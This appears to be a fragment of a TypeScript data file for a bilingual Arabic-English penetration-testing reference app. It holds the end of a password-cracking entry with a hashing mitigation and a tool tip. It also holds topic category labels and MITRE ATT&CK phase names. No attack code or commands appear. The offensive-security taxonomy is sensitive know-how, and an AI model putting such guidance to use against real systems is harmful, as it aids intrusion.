    mitigation: 'استخدام خوارزميات بطيئة التشفير مثل Argon2id أو bcrypt مع Cost Factor عالي، وتطبيق سياسة كلمات مرور لا تقل عن 14-16 حرفاً.',
    notes: 'استخدم دائماً خيار --show لعرض النتائج بعد الانتهاء بدلاً من إعادة تشغيل الفحص من البداية.',
    createdAt: '2026-03-07T09:15:00.000Z',
    updatedAt: '2026-03-07T09:15:00.000Z'
  }
];

export const CATEGORY_LABELS: Record<string, { ar: string; en: string; icon: string }> = {
  all: { ar: 'كافة المواضيع', en: 'All Topics', icon: 'Shield' },
  recon: { ar: 'الاستطلاع وجمع المعلومات', en: 'Recon & OSINT', icon: 'Search' },
  web: { ar: 'اختراق تطبيقات الويب', en: 'Web Pentesting', icon: 'Globe' },
  network: { ar: 'اختراق الشبكات والاتصالات', en: 'Network & Wireless', icon: 'Wifi' },
  active_directory: { ar: 'اختراق Active Directory والنطاقات', en: 'Active Directory', icon: 'Network' },
  priv_esc: { ar: 'تصعيد الصلاحيات', en: 'Privilege Escalation', icon: 'TrendingUp' },
  password_cracking: { ar: 'كسر كلمات المرور والهاشات', en: 'Password Cracking', icon: 'Key' },
  post_exploit: { ar: 'ما بعد الاستغلال والأنفاق', en: 'Post-Exploitation & Pivot', icon: 'Terminal' },
  reverse_engineering: { ar: 'الهندسة العكسية والبرمجيات الخبيثة', en: 'Reverse Engineering', icon: 'Cpu' },
  cve_exploit: { ar: 'ثغرات CVE وهجمات مخصصة', en: 'CVE & Exploits', icon: 'Bug' },
};

export const MITRE_PHASES: MitrePhase[] = [
  'Reconnaissance',
  'Resource Development',
  'Initial Access',
  'Execution',
  'Persistence',
  'Privilege Escalation',
  'Defense Evasion',
  'Credential Access',
  'Discovery',
  'Lateral Movement',
  'Collection',
  'Command and Control',
  'Exfiltration',
  'Impact',
];

export const MITRE_PHASE_LABELS: Record<MitrePhase, { ar: string; en: string }> = {
  Reconnaissance: { ar: 'الاستطلاع', en: 'Reconnaissance' },
  'Resource Development': { ar: 'تطوير الموارد', en: 'Resource Development' },
  'Initial Access': { ar: 'الوصول الأولي', en: 'Initial Access' },
  Execution: { ar: 'التنفيذ', en: 'Execution' },
  Persistence: { ar: 'تثبيت التواجد', en: 'Persistence' },
  'Privilege Escalation': { ar: 'تصعيد الصلاحيات', en: 'Privilege Escalation' },
  'Defense Evasion': { ar: 'تخطي الدفاعات', en: 'Defense Evasion' },
  'Credential Access': { ar: 'سرقة التوثيق والهاشات', en: 'Credential Access' },
  Discovery: { ar: 'الاستكشاف الداخلي', en: 'Discovery' },
  'Lateral Movement': { ar: 'التحرك الجانبي', en: 'Lateral Movement' },
  Collection: { ar: 'جمع البيانات', en: 'Collection' },
  'Command and Control': { ar: 'التحكم والسيطرة C2', en: 'Command and Control' },
  Exfiltration: { ar: 'تهريب البيانات', en: 'Exfiltration' },
  Impact: { ar: 'التأثير والتعطيل', en: 'Impact' },
};
